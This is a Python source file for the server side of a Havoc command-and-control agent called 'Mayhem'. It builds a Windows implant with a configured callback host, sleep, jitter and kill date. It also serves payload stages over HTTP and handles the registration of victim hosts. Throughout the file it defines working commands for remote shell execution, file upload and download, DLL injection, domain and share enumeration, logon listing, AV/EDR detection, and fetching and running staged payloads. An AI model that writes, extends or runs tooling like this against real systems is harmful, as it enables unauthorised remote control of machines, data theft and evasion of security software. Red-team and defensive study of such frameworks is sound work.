import os
from base64 import b64decode, b64encode
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from struct import pack
from threading import Thread
from typing import ClassVar

from dotenv import load_dotenv

from havoc.agent import *
from havoc.service import HavocService

load_dotenv()

REGISTER_AGENT         = 0x187
GET_JOB                = 0x143
NO_JOB                 = 0x144
OUTPUT_AGENT           = 0x188
COMMAND_SHELL          = 0x152
COMMAND_UPLOAD         = 0x153
COMMAND_DOWNLOAD       = 0x154
COMMAND_EXIT           = 0x155
COMMAND_PROCLIST       = 0x156
COMMAND_INJECT_DLL     = 0x157
COMMAND_SYSINFO        = 0x158
COMMAND_WHOAMI         = 0x159
COMMAND_NET_ENUM       = 0x15A
COMMAND_SHARES         = 0x15B
COMMAND_LOGONS         = 0x15C
COMMAND_AVENUM         = 0x15D
COMMAND_SLEEP          = 0x15E
COMMAND_JOBLIST        = 0x15F
COMMAND_JOBKILL        = 0x160
COMMAND_STAGE          = 0x161

def _int_or(value, default):
    try:
        return int(str(value).strip())
    except (TypeError, ValueError):
        return default

def _host_or(value, default):
    text = "".join(ch for ch in str(value or "").strip() if ch.isalnum() or ch in ".-_:")
    return text or default

def _killdate_or(value):
    text = str(value or "").strip()
    if not text or text == "0":
        return 0
    digits = text.replace("-", "")
    if len(digits) != 8 or not digits.isdigit():
        return 0
    year = int(digits[:4])
    month = int(digits[4:6])
    day = int(digits[6:])
    if year < 1970 or month < 1 or month > 12 or day < 1 or day > 31:
        return 0
    return year * 10000 + month * 100 + day

def _hour_or(value):
    text = str(value or "").strip()
    if not text:
        return 0
    if ":" in text:
        text = text.split(":", 1)[0]
    hour = _int_or(text, -1)
    if hour < 0 or hour > 24:
        return 0
    return hour

STAGE_DIR = os.path.join( os.path.dirname( os.path.abspath( __file__ ) ), "stages" )
STAGE_CHUNK = 65536

class StageHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        parts = self.path.lstrip("/").rsplit("/", 1)
        if len(parts) != 2 or not parts[1].isdigit():
            self.send_response(404)
            self.end_headers()
            return
        name = os.path.basename(parts[0])
        path = os.path.join(STAGE_DIR, name)
        if not name or not os.path.isfile(path):
            self.send_response(404)
            self.end_headers()
            return
        idx = int(parts[1])
        with open(path, "rb") as f:
            f.seek(idx * STAGE_CHUNK)
            data = f.read(STAGE_CHUNK)
        if not data:
            self.send_response(404)
            self.end_headers()
            return
        self.send_response(200)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, format, *args):
        pass

def start_stage_server():
    port = _int_or(os.environ.get("stage_port", "8081"), 8081)
    if port <= 0:
        return
    try:
        server = ThreadingHTTPServer(("0.0.0.0", port), StageHandler)
    except OSError as e:
        print(f"[!] stage server failed: {e}")
        return
    Thread(target=server.serve_forever, daemon=True).start()
    print(f"[*] stage server on port {port}")

class MayhemShell(Command):
    Name        = "shell"
    Description = "executes a shell command"
    Help        = "shell [command]"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = [
        CommandParam("command", False, False),
    ]
    CommandId   = COMMAND_SHELL

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        packer.add_data(arguments["command"])
        return packer.get_buffer()

class MayhemUpload(Command):
    Name        = "upload"
    Description = "upload a file to the agent"
    Help        = "upload [local_file] [remote_path]"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = [
        CommandParam("local_file", True, False),
        CommandParam("remote_path", False, False),
    ]
    CommandId   = COMMAND_UPLOAD

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        packer.add_data(arguments["remote_path"])
        with open(arguments["local_file"], "rb") as f:
            file_content = f.read()
        packer.buffer += pack("<L", len(file_content)) + file_content
        packer.length += 4 + len(file_content)
        return packer.get_buffer()

class MayhemDownload(Command):
    Name        = "download"
    Description = "download a file from the agent"
    Help        = "download [remote_path]"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = [
        CommandParam("remote_path", False, False),
    ]
    CommandId   = COMMAND_DOWNLOAD

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        packer.add_data(arguments["remote_path"])
        return packer.get_buffer()

class MayhemProcList(Command):
    Name        = "proclist"
    Description = "list running processes"
    Help        = "proclist"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = []
    CommandId   = COMMAND_PROCLIST

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        return packer.get_buffer()

class MayhemInjectDLL(Command):
    Name        = "inject"
    Description = "inject a DLL into a remote process"
    Help        = "inject [process_name] [dll_path]"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = [
        CommandParam("process_name", False, False),
        CommandParam("dll_path", False, False),
    ]
    CommandId   = COMMAND_INJECT_DLL

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        packer.add_data(arguments["process_name"])
        packer.add_data(arguments["dll_path"])
        return packer.get_buffer()

class MayhemSysInfo(Command):
    Name        = "sysinfo"
    Description = "host / os / arch / mem / uptime / elevated"
    Help        = "sysinfo"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = []
    CommandId   = COMMAND_SYSINFO

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        return packer.get_buffer()

class MayhemWhoami(Command):
    Name        = "whoami"
    Description = "current user, sid, integrity, privileges, groups"
    Help        = "whoami"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = []
    CommandId   = COMMAND_WHOAMI

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        return packer.get_buffer()

class MayhemNetEnum(Command):
    Name        = "net_enum"
    Description = "domain users / groups / computers / time"
    Help        = "net_enum"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = []
    CommandId   = COMMAND_NET_ENUM

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        return packer.get_buffer()

class MayhemShares(Command):
    Name        = "shares"
    Description = "list local smb shares"
    Help        = "shares"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = []
    CommandId   = COMMAND_SHARES

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        return packer.get_buffer()

class MayhemLogons(Command):
    Name        = "logons"
    Description = "list logon sessions"
    Help        = "logons"
    NeedAdmin   = True
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = []
    CommandId   = COMMAND_LOGONS

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        return packer.get_buffer()

class MayhemAvEnum(Command):
    Name        = "avenum"
    Description = "look for av / edr processes and drivers"
    Help        = "avenum"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = []
    CommandId   = COMMAND_AVENUM

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        return packer.get_buffer()

class MayhemExit(Command):
    Name        = "exit"
    Description = "terminate the agent"
    Help        = "exit"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = []
    CommandId   = COMMAND_EXIT

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        return packer.get_buffer()

class MayhemSleep(Command):
    Name        = "sleep"
    Description = "set beacon sleep delay and jitter"
    Help        = "sleep [delay] [jitter]"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = [
        CommandParam("delay", False, False),
        CommandParam("jitter", False, True),
    ]
    CommandId   = COMMAND_SLEEP

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        packer.add_int(_int_or(arguments.get("delay", ""), -1))
        packer.add_int(_int_or(arguments.get("jitter", ""), -1))
        return packer.get_buffer()

class MayhemJobList(Command):
    Name        = "joblist"
    Description = "list active jobs"
    Help        = "joblist"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = []
    CommandId   = COMMAND_JOBLIST

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        return packer.get_buffer()

class MayhemJobKill(Command):
    Name        = "jobkill"
    Description = "kill an active job"
    Help        = "jobkill [id]"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = [
        CommandParam("id", False, False),
    ]
    CommandId   = COMMAND_JOBKILL

    def job_generate(self, arguments: dict) -> bytes:
        packer = Packer()
        packer.add_int(self.CommandId)
        packer.add_int(_int_or(arguments.get("id", ""), 0))
        return packer.get_buffer()

class MayhemStage(Command):
    Name        = "stage"
    Description = "fetch and run a payload from the teamserver"
    Help        = "stage [path]"
    NeedAdmin   = False
    Mitr: ClassVar[list[str]] = []
    Params: ClassVar[list[CommandParam]] = [
        CommandParam("path", False, False),
    ]
    CommandId   = COMMAND_STAGE

    def job_generate(self, arguments: dict) -> bytes:
        path = str(arguments.get("path", ""))
        if not path.startswith("/"):
            path = "/" + path
        packer = Packer()
        packer.add_int(self.CommandId)
        packer.add_data(path)
        return packer.get_buffer()

class Mayhem(AgentType):
    Name = "Mayhem"
    Author = "me1n + Hera + Cushz"
    Version = "0.1"
    Description = "3rd party agent created for Talon"
    MagicValue = 0x6D61796F   # 'mayo'
    Arch: ClassVar[list[str]] = ["x64"]
    Formats: ClassVar[list[dict]] = [{"Name": "Windows Executable", "Extension": "exe"}]
    BuildingConfig: ClassVar[dict] = {
        "Host": "192.168.203.129",
        "Port": "8080",
        "Sleep": "10",
        "Jitter": "0",
        "KillDate": "0",
        "WorkStart": "0",
        "WorkEnd": "0",
        "StageHost": "",
        "StagePort": "8081",
    }
    Commands: ClassVar[list[Command]] = [
        MayhemShell(), MayhemUpload(), MayhemDownload(), MayhemProcList(),
        MayhemInjectDLL(), MayhemSysInfo(), MayhemWhoami(), MayhemNetEnum(),
        MayhemShares(), MayhemLogons(), MayhemAvEnum(), MayhemExit(),
        MayhemSleep(), MayhemJobList(), MayhemJobKill(), MayhemStage(),
    ]

    #builds the payload that the client requests. For example, if you select exe paylaod from ui, this builds the exe for you.
    def generate (self, config: dict) -> None:
        print( f"config: {config}" )

        self.builder_send_message( config[ 'ClientID' ], "Info", "hello from service builder" )
        self.builder_send_message( config[ 'ClientID' ], "Info", f"Options Config: {config['Options']}" )
        self.builder_send_message( config[ 'ClientID' ], "Info", f"Agent Config: {config['Config']}" )

        cfg = config.get( 'Config', {} ) or {}
        if not isinstance( cfg, dict ):
            cfg = {}
        host = _host_or( cfg.get( 'Host', '192.168.203.129' ), '192.168.203.129' )
        stage_host = _host_or( cfg.get( 'StageHost', '' ) or host, host )
        port = min( max( _int_or( cfg.get( 'Port', 8080 ), 8080 ), 1 ), 65535 )
        stage_port = min( max( _int_or( cfg.get( 'StagePort', 8081 ), 8081 ), 0 ), 65535 )
        sleep = min( max( _int_or( cfg.get( 'Sleep', 10 ), 10 ), 1 ), 86400 )
        jitter = min( max( _int_or( cfg.get( 'Jitter', 0 ), 0 ), 0 ), 100 )
        killdate = _killdate_or( cfg.get( 'KillDate', 0 ) )
        work_start = _hour_or( cfg.get( 'WorkStart', 0 ) )
        work_end = _hour_or( cfg.get( 'WorkEnd', 0 ) )

        with open( "Agent/Config.h", "w" ) as f:
            f.write( "#ifndef CONFIG_H\n" )
            f.write( "#define CONFIG_H\n\n" )
            f.write( f'#define CONFIG_HOST              L"{host}"\n' )
            f.write( f"#define CONFIG_PORT              {port}\n" )
            f.write( f"#define CONFIG_SLEEP             {sleep}\n" )
            f.write( f"#define CONFIG_JITTER            {jitter}\n" )
            f.write( f"#define CONFIG_KILLDATE          {killdate}\n" )
            f.write( f"#define CONFIG_WORK_START        {work_start}\n" )
            f.write( f"#define CONFIG_WORK_END          {work_end}\n" )
            f.write( f'#define CONFIG_STAGE_HOST        L"{stage_host}"\n' )
            f.write( f"#define CONFIG_STAGE_PORT        {stage_port}\n\n" )
            f.write( "#endif\n" )

        rc = os.system("cd Agent && cmake . && make")
        if rc != 0:
            self.builder_send_message( config[ 'ClientID' ], "Error", f"build failed: {rc}" )
            return

        with open("./Agent/mayo.exe", "rb") as f:
            data = f.read()

        self.builder_send_payload( config[ 'ClientID' ], self.Name + ".exe", data)

    def download_bytes(self, agent_id: str, file_name: str, content: bytes) -> None:
        self._Service_instance.send(
            json.dumps(
                {
                    "Head": {
                        "Type": "Agent"
                    },
                    "Body": {
                        "Type"    : "AgentOutput",
                        "AgentID" : agent_id,
                        "Callback" : {
                            "MiscType" : "download",
                            "FileName" : file_name,
                            "Size"     : len(content),
                            "Content"  : b64encode(content).decode("utf-8")
                        }
                    }
                }
            )
        )

    def response (self, response: dict) -> bytes:
        agent_header = response["AgentHeader"]
        agent_response = b64decode( response["Response"] )
        response_parser = Parser (agent_response, len(agent_response))
        Command = response_parser.parse_int()

        #Registering Agent if it is the first time
        if response["Agent"] == None:

            if Command == REGISTER_AGENT:
                print("Agent requesting to register")

                RegisterInfo = {
                    "AgentID"           : response_parser.parse_int(),#4 bytes
                    "Hostname"          : response_parser.parse_str(),#length prefix + chars
                    "Username"          : response_parser.parse_str(),
                    "Domain"            : response_parser.parse_str(),
                    "InternalIP"        : response_parser.parse_str(),
                    "Process Path"      : response_parser.parse_str(),
                    "Process ID"        : str(response_parser.parse_int()),
                    "Process Parent ID" : str(response_parser.parse_int()),
                    "Process Arch"      : response_parser.parse_int(),
                    "Process Elevated"  : response_parser.parse_int(),
                    "OS Build"          : str(response_parser.parse_int()) + "." + str(response_parser.parse_int()) + "." + str(response_parser.parse_int()) + "." + str(response_parser.parse_int()) + "." + str(response_parser.parse_int()), # (MajorVersion).(MinorVersion).(ProductType).(ServicePackMajor).(BuildNumber)
                    "OS Arch"           : response_parser.parse_int(),
                    "SleepDelay"             : response_parser.parse_int(),
                }

                RegisterInfo["Process Name"] = RegisterInfo["Process Path"].split("\\")[-1]
                RegisterInfo["OS Version"] = RegisterInfo["OS Build"]

                #These numbers are from SYSTEM_INFO struct in winnt.h
                if RegisterInfo[ "OS Arch" ] == 0:
                    RegisterInfo[ "OS Arch" ] = "x86"
                elif RegisterInfo[ "OS Arch" ] == 9:
                    RegisterInfo[ "OS Arch" ] = "x64/AMD64"
                elif RegisterInfo[ "OS Arch" ] == 5:
                    RegisterInfo[ "OS Arch" ] = "ARM"
                elif RegisterInfo[ "OS Arch" ] == 12:
                    RegisterInfo[ "OS Arch" ] = "ARM64"
                elif RegisterInfo[ "OS Arch" ] == 6:
                    RegisterInfo[ "OS Arch" ] = "Itanium-based"
                else:
                    RegisterInfo[ "OS Arch" ] = f"Unknown ({RegisterInfo['OS Arch']})"

            # Process Arch
                if RegisterInfo[ "Process Arch" ] == 5:
                    RegisterInfo[ "Process Arch" ] = "Unknown"

                elif RegisterInfo[ "Process Arch" ] == 10:
                    RegisterInfo[ "Process Arch" ] = "x86"

                elif RegisterInfo[ "Process Arch" ] == 15:
                    RegisterInfo[ "Process Arch" ] = "x64"

                elif RegisterInfo[ "Process Arch" ] == 20:
                    RegisterInfo[ "Process Arch" ] = "IA64"

                self.register( agent_header, RegisterInfo )

                return RegisterInfo[ 'AgentID' ].to_bytes( 4, 'little' ) # This is the agent ID that is generated for further use
            else:
                print( "This is not agent register request" )
        else:
            print(f"Something else: {Command}")

            AgentID = response["Agent"]["NameID"] # This is the str version of the existing agent ID but it comes under the name of NameID

            if Command == REGISTER_AGENT:
                print("Agent re-registering")
                try:
                    return int(AgentID).to_bytes(4, "little")
                except (TypeError, ValueError):
                    return b''

            if Command == GET_JOB:
                print("Get the list of jobs assigned to this agent.")

                Tasks = self.get_task_queue( response["Agent"])

                if len(Tasks) == 0:
                    Tasks = NO_JOB.to_bytes(4, 'little')

                print(f"Tasks: {Tasks.hex()}")
                return Tasks
            elif Command == OUTPUT_AGENT:
                Output = response_parser.parse_bytes().decode("utf-8", "replace")
                print("Output: \n" + Output)
                self.console_message(AgentID, "Done", "Recieved Output:", Output)

            elif Command == COMMAND_DOWNLOAD:
                FileName = response_parser.parse_bytes().decode("utf-8", "replace")
                FileContent = response_parser.parse_bytes()
                print(f"Download: {FileName} ({len(FileContent)} bytes)")
                self.console_message(AgentID, "Done", f"Downloaded {FileName}", f"{len(FileContent)} bytes")
                self.download_bytes(AgentID, FileName, FileContent)
            else:
                self.console_message(AgentID, "Error", f"Command not found: {Command:4x}", "")
        return b''

def main():
    endpoint = os.environ.get("service_endpoint")
    password = os.environ.get("service_password")

    if not endpoint or not password:
        raise SystemExit(
            "[!] service_endpoint and service_password must be set.\n"
            "    Copy .env.example to .env and fill it in."
        )

    start_stage_server()
    service = HavocService(endpoint=endpoint, password=password)
    service.register_agent(Mayhem())


if __name__ == '__main__':
    main()
